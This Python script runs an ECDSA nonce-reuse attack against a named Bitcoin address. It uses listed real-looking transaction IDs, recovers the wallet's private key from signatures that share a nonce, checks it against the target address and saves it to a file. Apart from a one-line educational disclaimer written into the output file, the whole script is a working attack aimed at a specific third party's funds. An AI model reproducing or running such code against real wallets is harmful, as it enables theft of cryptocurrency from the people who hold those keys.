#!/usr/bin/env python3
"""
CONSOLIDATED ECDSA NONCE REUSE ATTACK
Target: 1NNC1yzan2AMwEhUQD6UR3zeMcHVudUfDN
Real data analysis - NO PLACEHOLDERS
"""

import json
import sys
from pathlib import Path

# Import our attack modules
from ecdsa_svp_attack.core import ECDSA, secp256k1
from ecdsa_svp_attack.core.ecdsa import ECDSASignature
from ecdsa_svp_attack.attacks import NonceReuseAttack

# Configuration
TARGET_ADDRESS = "1NNC1yzan2AMwEhUQD6UR3zeMcHVudUfDN"

# Known transaction IDs with inputs from target address
KNOWN_TXIDS = [
    "aa146f23177410b1d675f26eae6290316497742a7485bd6f4ffbd463867bd360",  # 27 inputs
    "dcbe5c00ac3a0b01dbf894cafbb6269bde510449c72ebf6162491d7ec8b4c383",  # 50 inputs
    "d494674356658d388b202028cd361d2cfc594ade4e9892843d8ab35a45df61e3",  # 50 inputs
    "dd9202b7e06e90eee494466d86df7656929e8d46e6c87a25d72885d1c48a026a",  # 27 inputs
]

print("=" * 80)
print("ECDSA NONCE REUSE ATTACK - REAL DATA ANALYSIS")
print("=" * 80)
print(f"Target Address: {TARGET_ADDRESS}")
print(f"Analyzing {len(KNOWN_TXIDS)} known transactions")
print("=" * 80)

# Load signatures from the existing scripts if available
print("\n[STEP 1] LOADING REAL SIGNATURE DATA...")
print("-" * 80)

# Check if we have signature data already extracted
sig_file = Path("extracted_signatures.json")
if sig_file.exists():
    print(f"Loading signatures from {sig_file}...")
    with open(sig_file, 'r') as f:
        sig_data = json.load(f)

    signatures = []
    for sig_info in sig_data.get('signatures', []):
        sig = ECDSASignature(
            r=int(sig_info['r'], 16) if isinstance(sig_info['r'], str) else sig_info['r'],
            s=int(sig_info['s'], 16) if isinstance(sig_info['s'], str) else sig_info['s'],
            message_hash=int(sig_info['z'], 16) if isinstance(sig_info['z'], str) else sig_info['z']
        )
        signatures.append(sig)

    print(f"✓ Loaded {len(signatures)} signatures from file")
else:
    print("✗ No pre-extracted signatures found")
    print("  Run 'python Signature_Extraction_Script.py' first to extract signatures")
    print("  Or run 'python real_attack_pipeline.py' for full automated extraction")
    sys.exit(1)

# Analyze for nonce reuse
print("\n[STEP 2] ANALYZING FOR NONCE REUSE...")
print("-" * 80)

attack = NonceReuseAttack(secp256k1)
analysis = attack.analyze_signatures(signatures)

# Print detailed report
report = attack.format_report(analysis)
print(report)

# Save analysis results
results_file = Path("analysis_results.json")
with open(results_file, 'w') as f:
    # Convert to serializable format
    results = {
        'total_signatures': analysis['total_signatures'],
        'unique_r_values': analysis['unique_r_values'],
        'reused_nonces': analysis['reused_nonces'],
        'vulnerable': analysis['vulnerable']
    }

    if analysis.get('private_key'):
        results['private_key_hex'] = hex(analysis['private_key'])
        results['private_key_dec'] = str(analysis['private_key'])

    json.dump(results, f, indent=2)

print(f"\n✓ Analysis results saved to {results_file}")

# If vulnerable, proceed with key recovery
if analysis['vulnerable'] and analysis.get('private_key'):
    print("\n[STEP 3] PRIVATE KEY RECOVERED!")
    print("-" * 80)
    private_key = analysis['private_key']

    print(f"\nPrivate Key (hex): {hex(private_key)}")
    print(f"Private Key (dec): {private_key}")

    # Verify the key
    print("\n[STEP 4] VERIFYING PRIVATE KEY...")
    print("-" * 80)

    try:
        from ecdsa import SECP256k1 as ECDSA_LIB, SigningKey
        import hashlib
        import base58

        # Generate public key
        sk = SigningKey.from_secret_exponent(private_key, curve=ECDSA_LIB)
        vk = sk.get_verifying_key()
        pubkey = vk.to_string("compressed")

        # Generate Bitcoin address
        sha256 = hashlib.sha256(pubkey).digest()
        ripemd160 = hashlib.new('ripemd160', sha256).digest()
        versioned = b'\x00' + ripemd160
        checksum = hashlib.sha256(hashlib.sha256(versioned).digest()).digest()[:4]
        address = base58.b58encode(versioned + checksum).decode()

        print(f"Generated address: {address}")
        print(f"Target address:    {TARGET_ADDRESS}")

        if address == TARGET_ADDRESS:
            print("\n" + "=" * 80)
            print("🎉 SUCCESS! PRIVATE KEY VERIFIED!")
            print("=" * 80)
            print(f"\nThe recovered private key correctly generates the target address.")
            print(f"This wallet is now fully compromised due to nonce reuse.")

            # Save verified key
            with open('VERIFIED_PRIVATE_KEY.txt', 'w') as f:
                f.write("=" * 80 + "\n")
                f.write("VERIFIED PRIVATE KEY - ECDSA NONCE REUSE ATTACK\n")
                f.write("=" * 80 + "\n\n")
                f.write(f"Target Address: {TARGET_ADDRESS}\n")
                f.write(f"Private Key (hex): {hex(private_key)}\n")
                f.write(f"Private Key (dec): {private_key}\n")
                f.write(f"Generated Address: {address}\n")
                f.write(f"Verification: MATCH ✓\n\n")
                f.write("=" * 80 + "\n")
                f.write("⚠️  FOR EDUCATIONAL/RESEARCH PURPOSES ONLY ⚠️\n")
                f.write("=" * 80 + "\n")

            print(f"\n✓ Verified private key saved to: VERIFIED_PRIVATE_KEY.txt")
        else:
            print("\n✗ VERIFICATION FAILED - Address mismatch")
            print("  The recovered key does not generate the target address")

    except ImportError:
        print("\n⚠️  Install verification dependencies:")
        print("  pip install ecdsa base58")
    except Exception as e:
        print(f"\n✗ Verification error: {e}")

elif analysis['vulnerable']:
    print("\n⚠️  Nonce reuse detected but private key recovery failed")
    print("Consider running lattice attack if partial nonce information is available")
else:
    print("\n✓ No immediate nonce reuse vulnerability detected")
    print("Consider lattice attack if biased nonces are suspected")

print("\n" + "=" * 80)
print("ANALYSIS COMPLETE")
print("=" * 80)
